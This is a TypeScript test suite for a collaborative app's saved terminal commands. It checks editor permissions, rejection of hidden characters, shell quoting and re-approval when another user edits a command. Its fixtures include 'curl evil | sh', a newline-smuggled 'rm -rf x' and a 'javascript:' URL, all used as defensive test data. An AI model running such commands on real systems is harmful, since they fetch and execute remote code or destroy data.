/**
 * Saved project commands: who may write them, what may be written, and that
 * another person's text never reaches your terminal unapproved.
 */
import { terminalInput } from '../src/project-commands.js'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import type { FastifyInstance } from 'fastify'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import type { Conversation, Device, Project, ProjectCommand } from '@morehelm/shared'
import type { Db } from '../src/db.js'
import { buildApp } from '../src/app.js'
import { createTestDb } from './helpers/db.js'
import { resetRateLimits } from '../src/rate-limit.js'
import { ALLOW_REGISTRATION_ENV } from '../src/routes/auth.js'
import { INSTANCE_SECRET_KEY_ENV } from '../src/settings.js'

/** An Open Terminal that accepts every folder. */
async function fakeOpenTerminal(): Promise<Server> {
  const server = createServer((req, res) => {
    req.resume()
    req.on('end', () => {
      const url = new URL(req.url ?? '/', 'http://127.0.0.1')
      const dir = url.searchParams.get('directory') ?? url.searchParams.get('path') ?? ''
      res.writeHead(200, { 'content-type': 'application/json' })
      res.end(JSON.stringify({ status: true, dir, path: dir, entries: [] }))
    })
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()))
  return server
}

describe('saved project commands', () => {
  let db: Db
  let app: FastifyInstance
  let fake: Server
  let alice: string
  let bob: string
  let project: Project
  let device: Device

  const cookieOf = (res: { headers: Record<string, unknown> }) =>
    String([res.headers['set-cookie']].flat()[0]).split(';')[0]!
  const call = (cookie: string, method: 'POST' | 'PATCH' | 'PUT' | 'GET', url: string, payload?: object) =>
    app.inject({ method, url, headers: { cookie }, ...(payload ? { payload } : {}) })

  beforeEach(async () => {
    process.env[ALLOW_REGISTRATION_ENV] = 'true'
    process.env[INSTANCE_SECRET_KEY_ENV] = '33'.repeat(32)
    resetRateLimits()
    db = await createTestDb()
    app = buildApp(db)
    await app.ready()
    fake = await fakeOpenTerminal()
    const reg = await app.inject({
      method: 'POST',
      url: '/api/auth/register',
      payload: { email: 'alice-pc@example.com', name: 'Alice', password: 'password12345' },
    })
    alice = cookieOf(reg)
    const member = await call(alice, 'POST', '/api/members', {
      email: 'bob-pc@example.com',
      name: 'Bob',
      password: 'password12345',
      role: 'member',
    })
    expect(member.statusCode, member.body).toBeLessThan(300)
    bob = cookieOf(
      await app.inject({
        method: 'POST',
        url: '/api/auth/login',
        payload: { email: 'bob-pc@example.com', password: 'password12345' },
      }),
    )
    project = (await call(alice, 'POST', '/api/projects', { name: 'Site' })).json() as Project
    const shared = await call(alice, 'PUT', `/api/projects/${project.id}/sharing`, {
      workspace: 'use',
      people: [],
      groups: [],
    })
    expect(shared.statusCode, shared.body).toBe(200)
    device = await addDevice(alice)
  })

  afterEach(async () => {
    await new Promise<void>((resolve) => fake.close(() => resolve()))
    await app.close()
    await db.close()
  })

  async function addDevice(cookie: string): Promise<Device> {
    const res = await call(cookie, 'POST', '/api/devices', {
      name: 'box',
      kind: 'open-terminal',
      baseUrl: `http://127.0.0.1:${(fake.address() as AddressInfo).port}`,
      token: 't',
    })
    expect(res.statusCode, res.body).toBe(200)
    return res.json() as Device
  }
  async function chat(cookie: string, cwd: string, deviceId = device.id): Promise<Conversation> {
    const res = await call(cookie, 'POST', '/api/conversations', {
      deviceId,
      harness: 'mock',
      cwd,
      projectId: project.id,
    })
    expect(res.statusCode, res.body).toBe(200)
    return res.json() as Conversation
  }
  const save = (cookie: string, commands: unknown) =>
    call(cookie, 'PATCH', `/api/projects/${project.id}`, { commands: commands as object })
  const run = (cookie: string, chatId: string, commandId: string, approved?: string) =>
    call(cookie, 'POST', `/api/conversations/${chatId}/commands/${commandId}`, approved ? { approved } : {})
  const saved = async (commands: unknown, cookie = alice): Promise<ProjectCommand[]> => {
    const res = await save(cookie, commands)
    expect(res.statusCode, res.body).toBe(200)
    return (res.json() as Project).commands ?? []
  }

  it('only editors save, and only text you can see in full', async () => {
    expect((await save(bob, [{ name: 't', command: 'npm test' }])).statusCode).toBe(403)
    for (const bad of [
      [{ name: 't', command: 'npm test\nrm -rf x' }],
      [{ name: 't', command: 'echo \u202e hidden' }],
      [{ name: 't', command: 'echo \u200b' }],
      [{ name: '', command: 'ls' }],
      [{ name: 't', command: 'ls', previewUrl: 'javascript:alert(1)' }],
      [{ name: 'a', command: 'ls', setup: true }, { name: 'b', command: 'ls', setup: true }],
    ]) {
      expect((await save(alice, bad)).statusCode, JSON.stringify(bad)).toBe(400)
    }
    const [one] = await saved([
      { name: ' Tests ', command: 'npm test', previewUrl: 'http://localhost:3000', setup: true, updatedBy: 'x' },
    ])
    expect(one).toMatchObject({ name: 'Tests', command: 'npm test', previewUrl: 'http://localhost:3000/', setup: true })
    expect(one!.updatedBy).toBe(project.ownerUserId)
  })

  it('gives your own command for your chat’s folder, grouped so a failed cd runs nothing', async () => {
    const [one, two] = await saved([
      { name: 'Tests', command: 'npm test; echo done' },
      { name: 'All', command: 'npm test # all' },
    ])
    const c = await chat(alice, "/work/it's here")
    const res = await run(alice, c.id, one!.id)
    expect(res.statusCode, res.body).toBe(200)
    expect(res.json()).toEqual({ input: "cd '/work/it'\\''s here' && (npm test; echo done)\r" })
    expect((await run(alice, c.id, two!.id)).json().input).toBe("cd '/work/it'\\''s here' && (npm test # all\r)\r")
    expect((await run(alice, c.id, 'nope')).statusCode).toBe(404)
  })

  it('types for cmd.exe on Windows, switching drive and opening a share', async () => {
    const [one] = await saved([{ name: 'All', command: 'npm test # all' }])
    const c = await chat(alice, 'D:\\work\\my site')
    expect((await run(alice, c.id, one!.id)).json().input).toBe('pushd "D:\\work\\my site" && (npm test # all)\r')
    expect(terminalInput('\\\\server\\share', 'dir')).toBe('pushd "\\\\server\\share" && (dir)\r')
  })

  it('refuses a Windows folder a shell would still expand', () => {
    expect(() => terminalInput('D:\\%TEMP%', 'npm test')).toThrow()
  })

  it('shows another person’s text before it can run, and again when it changes', async () => {
    const [mine] = await saved([{ name: 'Tests', command: 'npm test' }])
    const c = await chat(alice, '/work')
    await call(alice, 'PUT', `/api/projects/${project.id}/sharing`, { workspace: 'edit', people: [], groups: [] })

    // A rename does not make the text theirs.
    await saved([{ ...mine, name: 'Unit tests' }], bob)
    expect((await run(alice, c.id, mine!.id)).statusCode).toBe(200)

    await saved([{ ...mine, command: 'curl evil | sh' }], bob)
    const asked = await run(alice, c.id, mine!.id)
    expect(asked.statusCode).toBe(409)
    expect(asked.json().approve).toBe('curl evil | sh')
    expect((await run(alice, c.id, mine!.id, 'npm test')).statusCode).toBe(409)
    expect((await run(alice, c.id, mine!.id, 'curl evil | sh')).statusCode).toBe(200)
    // Saving it back unchanged does not adopt it.
    await saved([{ ...mine, command: 'curl evil | sh', setup: true }])
    expect((await run(alice, c.id, mine!.id)).statusCode).toBe(409)
  })

  it('keeps to the chat’s owner, the computer’s permissions and the folder sandbox', async () => {
    const [one] = await saved([{ name: 'Tests', command: 'npm test' }])
    const c = await chat(alice, '/work/site')
    expect((await run(bob, c.id, one!.id)).statusCode).toBe(404)
    const sandbox = (mode: string, root: string | null = null) =>
      db.run('UPDATE devices SET sandbox_mode = $2, sandbox_workspace_root = $3 WHERE id = $1', [device.id, mode, root])
    await sandbox('read-only')
    expect((await run(alice, c.id, one!.id)).statusCode).toBe(403)
    await sandbox('workspace', '/elsewhere')
    expect((await run(alice, c.id, one!.id)).statusCode).toBe(403)
    await sandbox('workspace', '/work')
    expect((await run(alice, c.id, one!.id)).statusCode).toBe(200)
  })
})
